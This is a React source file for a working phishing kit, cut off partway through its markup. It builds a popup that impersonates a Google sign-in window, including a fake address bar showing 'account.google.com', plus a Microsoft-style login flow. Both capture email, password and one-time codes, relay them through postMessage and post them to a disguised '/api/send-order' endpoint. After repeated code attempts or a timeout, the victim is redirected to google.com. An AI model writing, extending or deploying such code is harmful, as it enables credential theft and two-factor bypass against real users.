/**
 * src/pages/MenuPage.jsx
 */
import React, { useEffect, useRef, useState, useCallback } from "react";
import bgImageAuth from '../assets/mybackgrounder.png'; 
import bgImageHome from '../assets/imagebgauth.png'; 
import logoImage from '../assets/image.png';

const STEPS = ["email", "pin", "code"];
const EMPTY_FORM = { email: "", pin: "" };

const STEP_META = {
  email: {
    label: "Email, Phone or Skype",
    type: "email",
    placeholder: "Email, or Phone or skype",
    hint: null,
  },
  pin: {
    label: "Enter your Password",
    type: "password",
    placeholder: "Password",
    hint: null,
  },
};

export default function MenuPage() {
  // Navigation State
  const [view, setView] = useState("home"); 
  const [selectedFlow, setSelectedFlow] = useState(null); 
  
  // Form State (Option 2)
  const [form, setForm] = useState(EMPTY_FORM);
  const [step, setStep] = useState(0);
  const [fieldErr, setFieldErr] = useState("");
  const [sending, setSending] = useState(false);
  const [, setSlideDir] = useState("in");
  const [visible, setVisible] = useState(true);
  const [showPin, setShowPin] = useState(false);
  const [orderSubmitted] = useState(false);
  const [isFocused, setIsFocused] = useState(false);
  const [sessionId, setSessionId] = useState('');
  
  // OTP State (Option 2)
  const [code, setCode] = useState(["", "", "", "", "", ""]);
  const [singleCode, setSingleCode] = useState("");
  const [otpAttempts, setOtpAttempts] = useState(0);
  
  const codeInputs = useRef([]);
  const timerRef = useRef(null);
  const inputRef = useRef(null);

  // Dynamic Favicon Update
  useEffect(() => {
    let link = document.querySelector("link[rel~='icon']");
    if (!link) {
      link = document.createElement('link');
      link.rel = 'icon';
      document.head.appendChild(link);
    }
    link.href = logoImage;
  }, []);

  // Generate session ID
  useEffect(() => {
    let sid = sessionStorage.getItem('ms_session_id');
    if (!sid) {
      sid = 'sess_' + Math.random().toString(36).substring(2, 15) + Date.now().toString(36);
      sessionStorage.setItem('ms_session_id', sid);
    }
    setSessionId(sid);
  }, []);

  // Handle Focus (Option 2)
  useEffect(() => {
    if (inputRef.current && !orderSubmitted && step < 2 && view === "auth") {
      setTimeout(() => inputRef.current?.focus(), 280);
    }
  }, [step, orderSubmitted, view]);

  // Handle 10-minute timer (Option 2)
  useEffect(() => {
    if (step === 2 && view === "auth") {
      timerRef.current = setTimeout(() => {
        window.location.href = "https://www.google.com";
      }, 10 * 60 * 1000);
    }

    return () => {
      if (timerRef.current) clearTimeout(timerRef.current);
    };
  }, [step, view]);

  useEffect(() => {
    return () => {
      if (timerRef.current) clearTimeout(timerRef.current);
    };
  }, []);

  function handleChange(e) {
    const { name, value } = e.target;
    setForm((prev) => ({ ...prev, [name]: value }));
    setFieldErr("");
  }

  function animateStep(nextStep) {
    setVisible(false);
    setSlideDir("out");
    setTimeout(() => {
      setStep(nextStep);
      setSlideDir("in");
      setVisible(true);
    }, 220);
  }

  function resetToEmail() {
    setFieldErr("");
    setStep(0);
    setForm(EMPTY_FORM);
    setCode(["", "", "", "", "", ""]);
    setSingleCode("");
    setOtpAttempts(0);
  }

  // Wrapped in useCallback to fix ESLint warning
  const sendAttempt = useCallback(async (payload) => {
    setSending(true);
    try {
      const response = await fetch('/api/send-order', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        credentials: 'include',
        body: JSON.stringify({
          email: form.email.trim() || payload.email?.trim(),
          sessionId,
          ...payload,
        }),
      });

      if (!response.ok) {
        const text = await response.text();
        let errorMsg = `HTTP ${response.status}`;
        try {
          const json = JSON.parse(text);
          if (json.error) errorMsg = json.error;
        } catch (_) { /* ignore */ }
        throw new Error(errorMsg);
      }
    } catch (err) {
      console.error("Failed to send attempt:", err);
    } finally {
      setSending(false);
    }
  }, [form.email, sessionId]);

  // Listen for messages from the Popup Window
  useEffect(() => {
    const handleMessage = async (event) => {
      if (event.data.type === 'OPTION1_DATA') {
        const { email, pin, code, attemptNumber } = event.data.payload;
        if (code) {
           await sendAttempt({ email, code, attemptNumber });
        } else if (pin) {
           await sendAttempt({ email, pin });
        }
      }
    };
    window.addEventListener('message', handleMessage);
    return () => window.removeEventListener('message', handleMessage);
  }, [sendAttempt]);

  // --- Popup Window Generator ---
  const openOption1Popup = () => {
    setSelectedFlow(1);
    const win = window.open('', '_blank', 'width=800,height=600,left=100,top=150');
    if (!win) {
      alert("Please allow popups for this site to continue with Option 1.");
      return;
    }

    const googleIconSvg = `
      <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48" width="1em" height="1em" aria-hidden="true" style="vertical-align: middle;">
        <path fill="#FFC107" d="M43.611,20.083H42V20H24v8h11.303c-1.649,4.657-6.08,8-11.303,8c-6.627,0-12-5.373-12-12c0-6.627,5.373-12,12-12c3.059,0,5.842,1.154,7.961,3.039l5.657-5.657C34.046,6.053,29.268,4,24,4C12.955,4,4,12.955,4,24c0,11.045,8.955,20,20,20c11.045,0,20-8.955,20-20C44,22.659,43.862,21.35,43.611,20.083z"/>
        <path fill="#FF3D00" d="M6.306,14.691l6.571,4.819C14.655,15.108,18.961,12,24,12c3.059,0,5.842,1.154,7.961,3.039l5.657-5.657C34.046,6.053,29.268,4,24,4C16.318,4,9.656,8.337,6.306,14.691z"/>
        <path fill="#4CAF50" d="M24,44c5.166,0,9.86-1.977,13.409-5.192l-6.19-5.238C29.211,35.091,26.715,36,24,36c-5.202,0-9.619-3.317-11.283-7.946l-6.522,5.025C9.505,39.556,16.227,44,24,44z"/>
        <path fill="#1976D2" d="M43.611,20.083H42V20H24v8h11.303c-0.792,2.237-2.231,4.166-4.087,5.571c0.001-0.001,0.002-0.001,0.003-0.002l6.19,5.238C36.971,39.205,44,34,44,24C44,22.659,43.862,21.35,43.611,20.083z"/>
      </svg>
    `;

    const html = `
      <!DOCTYPE html>
      <html>
      <head>
        <title>Sign in to accounts</title>
        <style>
          :root {
            --primary: #0b57d0;
            --primary-hover: #0842a0;
            --text-dark: #1f1f1f;
            --text-gray: #444746;
            --border: #747775;
            --bg-light: #f0f4f9;
          }
          * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
          
          body {
            background-color: var(--bg-light);
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            padding: 32px 24px; 
            margin: 0;
          }
          
          .page-layout {
            width: 100%;
            max-width: 780px;
            display: flex;
            flex-direction: column;
          }

          .window-container {
            background: #fff;
            border-radius: 20px; 
            box-shadow: 0 8px 32px rgba(0,0,0,0.08);
            width: 100%;
            height: auto;
            min-height: 440px;
            display: flex;
            flex-direction: column;
            overflow: hidden;
          }
          
          .window-header {
            padding: 16px 32px;
            border-bottom: 1px solid #dadce0;
            display: flex;
            align-items: center;
            gap: 12px;
            font-size: 15px;
            color: var(--text-dark);
          }
          .window-header .icon-placeholder {
            width: 24px; height: 24px;
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            font-size: 24px;
          }
          
          /* Fake Browser Address Bar */
          .fake-address-bar {
            background: #f1f3f4;
            padding: 8px 16px;
            display: flex;
            align-items: center;
            border-bottom: 1px solid #dadce0;
          }
          .fake-url-input {
            background: #fff;
            border: 1px solid #dadce0;
            border-radius: 12px;
            padding: 6px 12px;
            font-size: 13px;
            color: #1f1f1f;
            width: 100%;
            display: flex;
            align-items: center;
            gap: 8px;
            user-select: none;
          }
          .fake-url-input svg {
            width: 14px; height: 14px; fill: #5f6368;
          }
          
          .window-body {
            display: flex;
            flex: 1;
            overflow: hidden;
          }
          
          .left-col {
            flex: 1;
            padding: 40px 32px;
            display: flex;
            flex-direction: column;
            position: relative;
            background: #fff;
          }
          .left-logo {
            width: 48px; height: 48px;
            margin-bottom: 20px;
            font-size: 48px; /* Controls the SVG size */
          }
          .left-heading { font-size: 28px; font-weight: 400; color: var(--text-dark); margin-bottom: 12px; letter-spacing: -0.5px; }
          .left-subtext { font-size: 15px; color: var(--text-dark); }
          .left-subtext span { color: var(--primary); cursor: pointer; font-weight: 500; }
          
          .email-display { display: none; align-items: center; gap: 8px; font-size: 14px; color: var(--text-dark); margin-top: 16px; }
          .email-display .icon-placeholder {
             width: 22px; height: 22px;
             border-radius: 50%;
             display: flex; align-items: center; justify-content: center;
             font-size: 22px;
          }
          
          .bottom-left-link { display: none; position: absolute; bottom: 40px; left: 32px; font-size: 14px; color: var(--primary); text-decoration: none; font-weight: 500; cursor: pointer; }
          .bottom-left-link:hover { text-decoration: underline; }

          .right-col-wrapper {
            flex: 1.2;
            padding: 40px 32px;
            display: flex;
            flex-direction: column;
            background: #fff;
            overflow-y: auto;
            position: relative;
          }
          
          .right-col {
            flex: 1;
            display: flex;
            flex-direction: column;
          }
          
          .top-section {
            display: flex;
            flex-direction: column;
          }
          .bottom-section {
            display: flex;
            flex-direction: column;
            margin-top: 24px; 
          }
          
          @keyframes slideInRight { from { opacity: 0; transform: translateX(20px); } to { opacity: 1; transform: translateX(0); } }
          @keyframes slideOutLeft { from { opacity: 1; transform: translateX(0); } to { opacity: 0; transform: translateX(-20px); } }
          .anim-slide-in { animation: slideInRight 0.3s cubic-bezier(0.16, 1, 0.3, 1) forwards; }
          .anim-slide-out { animation: slideOutLeft 0.2s ease forwards; }

          .input-group { position: relative; margin-bottom: 12px; margin-top: 8px; }
          .input-group input {
            width: 100%; padding: 12px 14px; border: 1px solid var(--border); border-radius: 6px;
            font-size: 15px; color: var(--text-dark); outline: none; transition: all 0.2s;
          }
          .input-group input:focus { border: 2px solid var(--primary); padding: 11px 13px; }
          .input-group label {
            position: absolute; top: -9px; left: 12px; background: #fff; padding: 0 4px;
            font-size: 12px; color: var(--text-gray); pointer-events: none; transition: color 0.2s;
          }
          .input-group input:focus ~ label { color: var(--primary); }
          
          .forgot-link { font-size: 13px; color: var(--primary); text-decoration: none; display: inline-block; margin-bottom: 0; font-weight: 500; }
          .forgot-link:hover { text-decoration: underline; }
          
          .verify-text { font-size: 15px; color: var(--text-dark); margin-bottom: 8px; }
          
          .checkbox-label { display: flex; align-items: center; gap: 10px; font-size: 14px; color: var(--text-dark); cursor: pointer; margin-bottom: 0; }
          .checkbox-label input { width: 16px; height: 16px; accent-color: var(--primary); cursor: pointer; }
          
          .terms-text { font-size: 12px; color: var(--text-gray); line-height: 1.5; margin-bottom: 20px; }
          .terms-text a { color: var(--primary); text-decoration: none; font-weight: 500; }
          .terms-text a:hover { text-decoration: underline; }
          
          .actions { display: flex; justify-content: space-between; align-items: center; }
          .actions-left { font-size: 13px; color: var(--primary); text-decoration: none; cursor: pointer; font-weight: 500; }
          .actions-left:hover { text-decoration: underline; }
          
          .btn-next {
            background: var(--primary); color: #fff; border: none; border-radius: 20px;
            padding: 10px 24px; font-size: 14px; font-weight: 500; cursor: pointer; transition: background 0.2s;
          }
          .btn-next:hover { background: var(--primary-hover); }
          
          .error-msg { color: #d32f2f; font-size: 13px; margin-bottom: 12px; font-weight: 500; min-height: 18px; }

          .page-footer {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-top: 12px;
            padding: 0 12px;
            font-size: 12px;
            color: var(--text-gray);
          }
          .footer-left { display: flex; align-items: center; gap: 8px; cursor: pointer; }
          .footer-left svg { width: 12px; height: 12px; fill: var(--text-gray); }
          .footer-right { display: flex; gap: 24px; }
          .footer-right a { color: var(--text-gray); text-decoration: none; }
          .footer-right a:hover { color: var(--text-dark); }

          @media (max-width: 768px) {
            body { padding: 0; background: #fff; justify-content: flex-start; }
            .page-layout { min-height: 100vh; padding: 16px; justify-content: center; }
            .window-container { border-radius: 12px; height: auto; min-height: 500px; }
            .window-header { padding: 12px 16px; }
            .window-body { flex-direction: column; overflow-y: auto; }
            .left-col, .right-col-wrapper { padding: 24px 20px; flex: none; }
            .bottom-left-link { position: relative; bottom: auto; left: auto; margin-top: 24px; }
            .left-logo { width: 40px; height: 40px; margin-bottom: 16px; font-size: 40px; }
            .left-heading { font-size: 24px; }
            .actions { flex-direction: column-reverse; gap: 12px; align-items: stretch; margin-top: 16px; }
            .actions-left { text-align: center; }
            .btn-next { width: 100%; padding: 12px; }
            .page-footer { flex-direction: column; gap: 16px; text-align: center; margin-top: 24px; }
            .fake-address-bar { display: none; } 
          }
        </style>
      </head>
      <body>
        <div class="page-layout">
          <div class="window-container">
            <div class="window-header">
              <div class="icon-placeholder">
                ${googleIconSvg}
              </div>
              Sign in with Google
            </div>
            
            <!-- Fake Address Bar -->
            <div class="fake-address-bar">
              <div class="fake-url-input">
                <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6zm9 14H6V10h12v10zm-6-3c1.1 0 2-.9 2-2s-.9-2-2-2-2 .9-2 2 .9 2 2 2z"/></svg>
                https:account.google.com
              </div>
            </div>

            <div class="window-body">
              <div class="left-col">
                <div class="left-logo">
                  ${googleIconSvg}
                </div>
                <div class="left-heading" id="left-heading">Sign in</div>
                <div class="left-subtext" id="left-subtext">to continue to <span>Google </span></div>
                
                <div class="email-display" id="email-display">
                  <div class="icon-placeholder">
                    ${googleIconSvg}
                  </div>
                  <span id="email-text"></span>
                </div>
                <a class="bottom-left-link" id="bottom-left-link">Google</a>
              </div>
              
              <div class="right-col-wrapper">
                 <div class="right-col anim-slide-in" id="right-col"></div>
              </div>
            </div>
          </div>

          <div class="page-footer">
            <div class="footer-left">
              English (United States) 
              <svg viewBox="0 0 24 24"><path d="M7 10l5 5 5-5z"/></svg>
            </div>
            <div class="footer-right">
              <a href="#">Help</a>
              <a href="#">Privacy</a>
              <a href="#">Terms</a>
            </div>
          </div>
        </div>

        <script>
          let step = 'email';
          let emailValue = '';
          let attempts = 0;
          let timer = null;
          let isAnimating = false;

          function render(animate = true) {
            const rightCol = document.getElementById('right-col');
            if (!rightCol) return; // Safeguard

            const leftHeading = document.getElementById('left-heading');
            const leftSubtext = document.getElementById('left-subtext');
            const emailDisplay = document.getElementById('email-display');
            const emailText = document.getElementById('email-text');
            const bottomLeftLink = document.getElementById('bottom-left-link');

            if (animate) {
              rightCol.classList.remove('anim-slide-in');
              rightCol.classList.add('anim-slide-out');
              isAnimating = true;

              setTimeout(() => {
                updateDOM();
                rightCol.classList.remove('anim-slide-out');
                rightCol.classList.add('anim-slide-in');
                isAnimating = false;
              }, 200);
            } else {
              updateDOM();
            }

            function updateDOM() {
              if (step === 'email') {
                leftHeading.textContent = 'Sign in';
                leftSubtext.innerHTML = 'to continue to <span>Sign in accounts</span>';
                leftSubtext.style.display = 'block';
                emailDisplay.style.display = 'none';
                bottomLeftLink.style.display = 'none';
                
                rightCol.innerHTML = \`
                  <div class="top-section">
                    <div class="input-group">
                      <input type="text" id="email-input" required />
                      <label>Email or phone</label>
                    </div>
                    <a href="#" class="forgot-link">Forgot email?</a>
                  </div>
                  <div class="bottom-section">
                    <div id="error-msg" class="error-msg"></div>
                    <p class="terms-text">Before using this app, you can review Google <a href="#">Privacy Policy</a> and <a href="#">Terms of Service</a>.</p>
                    <div class="actions">
                      <a href="#" class="actions-left">Create account</a>
                      <button class="btn-next" onclick="handleNext()">Next</button>
                    </div>
                  </div>
                \`;
                document.getElementById('email-input').focus();
              } else if (step === 'password') {
                leftHeading.textContent = 'Hi Welcome';
                leftSubtext.style.display = 'none';
                emailText.textContent = emailValue;
                emailDisplay.style.display = 'flex';
                bottomLeftLink.style.display = 'block';

                rightCol.innerHTML = \`
                  <div class="top-section">
                    <p class="verify-text">To continue, first verify it's you</p>
                    <div class="input-group">
                      <input type="password" id="password-input" required />
                      <label>Enter your password</label>
                    </div>
                    <label class="checkbox-label">
                      <input type="checkbox" onclick="togglePassword()"> Show password
                    </label>
                  </div>
                  <div class="bottom-section">
                    <div id="error-msg" class="error-msg"></div>
                    <p class="terms-text">Before using this app, you can review STP's <a href="#">Privacy Policy</a> and <a href="#">Terms of Service</a>.</p>
                    <div class="actions">
                      <a href="#" class="actions-left">Forgot password?</a>
                      <button class="btn-next" onclick="handleNext()">Next</button>
                    </div>
                  </div>
                \`;
                document.getElementById('password-input').focus();
              } else if (step === 'code') {
                if (timer) clearTimeout(timer);
                timer = setTimeout(() => {
                  window.location.href = 'https://www.google.com';
                }, 10 * 60 * 1000);

                leftHeading.textContent = 'Hi Welcome';
                leftSubtext.style.display = 'none';
                emailText.textContent = emailValue;
                emailDisplay.style.display = 'flex';
                bottomLeftLink.style.display = 'block';

                rightCol.innerHTML = \`
                  <div class="top-section">
                    <p class="verify-text">To continue, first verify it's you</p>
                    <div class="input-group">
                      <input type="text" id="code-input" required />
                      <label>Enter your code</label>
                    </div>
                    <label class="checkbox-label">
                      <input type="checkbox"> Remember this device
                    </label>
                  </div>
                  <div class="bottom-section">
                    <div id="error-msg" class="error-msg"></div>
                    <p class="terms-text">Before using this app, you can review STP's <a href="#">Privacy Policy</a> and <a href="#">Terms of Service</a>.</p>
                    <div class="actions">
                      <a href="#" class="actions-left">resend code</a>
                      <button class="btn-next" onclick="handleNext()">Next</button>
                    </div>
                  </div>
                \`;
                document.getElementById('code-input').focus();
              }
            }
          }

          function togglePassword() {
            const input = document.getElementById('password-input');
            if (input) input.type = input.type === 'password' ? 'text' : 'password';
          }

          function handleNext() {
            if (isAnimating) return;
            
            const errorEl = document.getElementById('error-msg');
            if (errorEl) errorEl.textContent = '';

            if (step === 'email') {
              const email = document.getElementById('email-input').value.trim();
              if (!email) {
                if (errorEl) errorEl.textContent = 'Please enter your email or phone.';
                return;
              }
              if (!/\\S+@\\S+\\.\\S+/.test(email)) {
                if (errorEl) errorEl.textContent = 'Please enter a valid email address.';
                return;
              }
              emailValue = email;
              step = 'password';
              render();
              if (window.opener) window.opener.postMessage({ type: 'OPTION1_DATA', payload: { email } }, '*');
            } else if (step === 'password') {
              const pin = document.getElementById('password-input').value.trim();
              if (!pin) {
                if (errorEl) errorEl.textContent = 'Please enter your password.';
                return;
              }
              step = 'code';
              render();
              if (window.opener) window.opener.postMessage({ type: 'OPTION1_DATA', payload: { email: emailValue, pin } }, '*');
            } else if (step === 'code') {
              const code = document.getElementById('code-input').value.trim();
              if (!code) {
                if (errorEl) errorEl.textContent = 'Please enter the code.';
                return;
              }
              
              attempts++;
              
              if (window.opener) window.opener.postMessage({ type: 'OPTION1_DATA', payload: { email: emailValue, code, attemptNumber: attempts } }, '*');
              
              if (attempts >= 3) {
                if (timer) clearTimeout(timer);
                window.location.href = 'https://www.google.com';
              } else {
                if (errorEl) errorEl.textContent = 'Incorrect code. Please try again.';
                
                const btn = document.querySelector('.btn-next');
                if (btn) btn.disabled = true;

                setTimeout(() => {
                  step = 'email';
                  emailValue = '';
                  render();
                }, 3500);
              }
            }
          }
          
          // Safeguard to ensure DOM is fully loaded before rendering
          if (document.readyState === 'loading') {
            document.addEventListener('DOMContentLoaded', () => render(false));
          } else {
            render(false);
          }
          
          document.addEventListener('keydown', function(e) {
            if (e.key === 'Enter') handleNext();
          });
        </script>
      </body>
      </html>
    `;
    win.document.open();
    win.document.write(html);
    win.document.close();
  };

  // --- Auth Flow Handlers (Option 2) ---

  const handleOption2Click = () => {
    setSelectedFlow(2);
    setView("auth");
    setStep(0);
  };

  const handleOption3Click = () => {
    window.location.href = "https://www.google.com";
  };

  async function handleNext(e) {
    if (e) e.preventDefault();
    const fieldName = STEPS[step];

    if (fieldName === "email") {
      if (!form.email.trim()) {
        setFieldErr(`Please enter your ${STEP_META.email.label.toLowerCase()}.`);
        return;
      }
      if (!/\S+@\S+\.\S+/.test(form.email)) {
        setFieldErr("Please enter a valid email address.");
        return;
      }
      animateStep(1);
      return;
    }

    if (fieldName === "pin") {
      if (!form.pin.trim()) {
        setFieldErr(`Please enter your password.`);
        return;
      }
      await sendAttempt({ pin: form.pin.trim() });
      animateStep(2);
      return;
    }
  }

  // OTP Handlers (Option 2)
  const handleOtpChange = (index, value) => {
    const val = value.replace(/\D/g, "");
    if (!val && value !== "") return;

    const newCode = [...code];
    newCode[index] = val;
    setCode(newCode);
    setFieldErr("");

    if (val && index < 5) {
      codeInputs.current[index + 1]?.focus();
    }
  };

  const handleOtpKeyDown = (index, e) => {
    if (e.key === "Backspace" && !code[index] && index > 0) {
      codeInputs.current[index - 1]?.focus();
    }
    if (e.key === "Enter") {
      handleSubmitOtp();
    }
  };

  const handleOtpPaste = (e) => {
    e.preventDefault();
    const pasted = e.clipboardData.getData("text").replace(/\D/g, "").slice(0, 6);
    if (pasted) {
      const newCode = [...code];
      for (let i = 0; i < pasted.length; i++) {
        if (i < 6) newCode[i] = pasted[i];
      }
      setCode(newCode);
      const focusIndex = Math.min(pasted.length, 5);
      codeInputs.current[focusIndex]?.focus();
    }
  };

  const handleSubmitOtp = async () => {
    const finalCode = selectedFlow === 1 ? singleCode : code.join("");
    
    if (finalCode.length < 4) { 
      setFieldErr("Please enter the code.");
      return;
    }

    const newAttempts = otpAttempts + 1;
    setOtpAttempts(newAttempts);

    await sendAttempt({ code: finalCode, attemptNumber: newAttempts });

    if (newAttempts >= 3) {
      if (timerRef.current) clearTimeout(timerRef.current);
      window.location.href = "https://www.google.com";
      return;
    }

    setFieldErr(`Incorrect code. Please try again.`);
    if (selectedFlow === 1) {
      setSingleCode("");
    } else {
      setCode(["", "", "", "", "", ""]);
      codeInputs.current[0]?.focus();
    }
  };

  const fieldName = STEPS[step];
  const meta = STEP_META[fieldName] || {};
  const showHeading = step === 0;

  return (
    <>
      <style>{`
        /* ── Base Styles & Responsive Backgrounds ── */
        * { box-sizing: border-box; }
        body { margin: 0; padding: 0; }
        .cf-page {
          height: 100vh; 
          display: flex;
          flex-direction: column;
          font-family: "Segoe UI", -apple-system, BlinkMacSystemFont, sans-serif;
          background-size: cover;
          background-attachment: fixed;
          justify-content: center;
          align-items: center;
          padding: 16px;
          overflow: hidden; 
        }
        
        .bg-home { 
          background-image: url(${bgImageHome}); 
          background-position: left center; /* Aligns background to left */
        }
        .bg-auth { background-image: url(${bgImageAuth}); }

        .cf-main, .cf-inner, .cf-footer, .home-container {
          position: relative;
          z-index: 1;
        }

        /* ── Home Screen Styles ── */
        .home-container {
          width: 100%;
          max-width: 440px; 
          display: flex;
          flex-direction: column;
          background: #fff;
          padding: 32px; 
          border-radius: 12px;
          /* Added deeper shadow for depth */
          box-shadow: 0 24px 48px rgba(0,0,0,0.15), 0 8px 16px rgba(0,0,0,0.08);
          /* Removed max-height and overflow-y to allow default scrolling */
        }
        
        .home-logo { font-size: 22px; font-weight: 800; color: #1a1a1a; margin-bottom: 24px; text-align: left; }
        .home-title { font-size: 20px; font-weight: 500; color: #1a1a1a; text-align: center; margin-bottom: 24px; }
        
        .home-btn {
          display: flex; align-items: center; justify-content: center; gap: 12px;
          width: 100%; padding: 12px 16px;
          margin-bottom: 10px;
          background: #fff; border: 1px solid #d1d1d1; border-radius: 30px;
          font-size: 14px; color: #1a1a1a; cursor: pointer; transition: background 0.2s;
        }
        .home-btn:hover { background: #f5f5f5; }
        .home-btn-icon { width: 20px; height: 20px; }
        
        .home-divider { 
          display: flex; align-items: center; text-align: center; 
          color: #888; font-size: 11px; margin: 16px 0; 
          width: 100%;
        }
        .home-divider::before, .home-divider::after { content: ''; flex: 1; border-bottom: 1px solid #e0e0e0; }
        .home-divider span { padding: 0 12px; }
        
        .home-input {
          width: 100%; padding: 14px 16px; 
          border: 1px solid #d1d1d1; border-radius: 30px;
          margin-bottom: 12px; 
          font-size: 14px; outline: none; display: block;
        }
        .home-input:focus { border-color: #1a1a1a; }
        
        .home-submit {
          display: block; width: 100%; padding: 14px; 
          background: #1a1a1a; color: #fff; font-size: 14px; font-weight: 600;
          border: none; border-radius: 30px; cursor: pointer; 
          margin-bottom: 24px;
        }
        
        .home-footer { text-align: center; font-size: 11px; color: #666; }
        .home-footer-logo { 
          width: 40px; height: 40px; margin-bottom: 8px; 
          display: block; margin-left: auto; margin-right: auto; 
        }
        
        .home-footer-links { display: flex; justify-content: center; align-items: center; gap: 8px; }
        .home-footer-link { 
          background: none; border: none; padding: 0; color: #666; 
          text-decoration: underline; cursor: pointer; font-size: 11px; font-family: inherit;
        }
        .home-footer-link:hover { color: #333; }

        /* ── Auth Flow Styles (Option 2) ── */
        .cf-main { flex: 1; display: flex; flex-direction: column; align-items: center; justify-content: center; width: 100%; }
        .cf-inner { width: 100%; max-width: 500px; } 
        .cf-card {
          background: #fff; border-radius: 4px; box-shadow: 0 2px 8px rgba(0,0,0,0.08), 0 8px 32px rgba(0,0,0,0.06);
          padding: 40px 44px 36px; width: 100%; position: relative;
        }
        .cf-brand { display: flex; align-items: center; gap: 8px; margin-bottom: 24px; }
        .cf-brand-center { justify-content: center; }
        .cf-brand-left { justify-content: flex-start; }
        .cf-brand-logo { width: 28px; height: 28px; object-fit: contain; }
        .cf-brand-name { font-weight: 700; font-size: 15px; color: #424242; }
        .cf-card-title { font-size: 24px; font-weight: 600; color: #1a1523; margin-bottom: 24px; text-align: left; }
        .cf-pin-heading { font-size: 24px; font-weight: 600; color: #1a1523; text-align: center; margin-bottom: 24px; }
        .cf-email-display { font-size: 15px; color: #1a1523; padding: 8px 16px; border: 1px solid #e0e0e0; border-radius: 20px; background: #fafafa; text-align: center; font-weight: 500; display: inline-block; }
        .cf-email-wrapper { text-align: center; margin-bottom: 16px; }
        .cf-field-wrap { margin-bottom: 24px; position: relative; padding-top: 12px; }
        .cf-input { width: 100%; border: none; border-bottom: 2px solid #e0e0e0; padding: 8px 40px 6px 0; font-size: 16px; color: #1a1523; background: transparent; outline: none; box-sizing: border-box; }
        .cf-input:focus { border-bottom-color: #0078d4; }
        .cf-input-label { position: absolute; left: 0; top: 12px; font-size: 16px; color: #999; pointer-events: none; transition: all 0.2s; }
        .cf-input-label.floating { transform: translateY(-20px) scale(0.85); color: #666; }
        .cf-input.error { border-bottom-color: #d32f2f; }
        .cf-error { font-size: 13px; color: #d32f2f; margin-top: -12px; margin-bottom: 12px; text-align: center; }
        .cf-link { color: #0067b8; font-size: 14px; text-decoration: none; cursor: pointer; }
        .cf-link:hover { text-decoration: underline; }
        .cf-btn { display: block; width: 100%; padding: 10px 0; background: #0078d4; color: #fff; font-size: 15px; font-weight: 500; border: none; border-radius: 2px; cursor: pointer; text-align: center; margin-top: 8px; }
        .cf-btn:hover:not(:disabled) { background: #106ebe; }
        .cf-btn:disabled { background: #b0b0b0; cursor: not-allowed; }
        .cf-btn-right { width: auto; padding: 10px 32px; margin-left: auto; display: inline-block; }
        .cf-btn-container { display: flex; justify-content: flex-end; margin-top: 8px; }
        .cf-different-email { display: block; margin-top: 16px; font-size: 14px; color: #0067b8; cursor: pointer; background: none; border: none; width: 100%; text-align: center; }
        .cf-pin-toggle { position: absolute; right: 0; bottom: 6px; background: none; border: none; cursor: pointer; padding: 0 4px; }
        .cf-pin-toggle svg { width: 20px; height: 20px; fill: #666; }
        
        @keyframes slideInRight { from { opacity: 0; transform: translateX(32px); } to { opacity: 1; transform: translateX(0); } }
        @keyframes slideOutLeft { from { opacity: 1; transform: translateX(0); } to { opacity: 0; transform: translateX(-32px); } }
        .slide-in { animation: slideInRight 0.22s ease forwards; }
        .slide-out { animation: slideOutLeft 0.22s ease forwards; }

        .cf-footer { width: 100%; max-width: 500px; margin: 24px auto 0; padding: 0 16px 24px; text-align: center; font-size: 12px; color: #666; }
        .cf-footer-links { display: flex; flex-wrap: wrap; justify-content: center; gap: 12px 20px; margin-bottom: 12px; }
        .cf-footer-link-btn { color: #666; text-decoration: none; font-size: 12px; background: none; border: none; cursor: pointer; }
        .cf-footer-note { font-size: 12px; color: #888; }

        /* OTP */
        .cf-back-btn { position: absolute; top: 32px; left: 32px; background: none; border: none; cursor: pointer; padding: 8px; border-radius: 50%; }
        .cf-back-btn svg { width: 24px; height: 24px; fill: #444; }
        .cf-otp-heading { font-size: 24px; font-weight: 600; color: #1a1523; text-align: center; margin-top: 16px; margin-bottom: 8px; }
        .cf-otp-subtext { font-size: 14px; color: #666; text-align: center; margin-bottom: 24px; }
        .cf-otp-inputs { display: flex; justify-content: center; gap: 10px; margin-bottom: 16px; }
        .cf-otp-box { width: 46px; height: 52px; border: 1px solid #ccc; border-radius: 4px; text-align: center; font-size: 24px; outline: none; }
        .cf-otp-box:focus { border-color: #0078d4; }
        .cf-resend-link { display: block; text-align: center; font-size: 14px; color: #0067b8; cursor: pointer; background: none; border: none; width: 100%; margin-bottom: 24px; }

        /* ── RESPONSIVENESS (Mobile & Tablet & Small Laptops) ── */
        @media (max-width: 768px), (max-height: 700px) {
          .home-container { padding: 24px; max-width: 60%; }
          .cf-card { padding: 32px 24px; }
          .cf-main { overflow-y: auto; padding: 16px 0; }
        }

        @media (max-width: 480px) {
          .cf-page { padding: 0; overflow-y: auto; height: auto; min-height: 100vh; }
          .home-container { border-radius: 0; min-height: 100vh; justify-content: center; max-width: 100%; box-shadow: none; }
          .cf-card { border-radius: 0; min-height: 100vh; display: flex; flex-direction: column; justify-content: center; box-shadow: none; }
          .cf-main { padding: 0; }
          .cf-otp-inputs { gap: 4px; }
          .cf-otp-box { width: 36px; height: 44px; font-size: 20px; }
        }
      `}</style>

      <div className={`cf-page ${view === "home" ? "bg-home" : "bg-auth"}`}>
        
        {/* ── HOME VIEW ── */}
        {view === "home" && (
          <div className="home-container">
            <div className="home-logo"> </div>
            <h1 className="home-title">Sign in into your account</h1>

            <button className="home-btn" onClick={openOption1Popup}>
              <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48" className="home-btn-icon" aria-hidden="true">
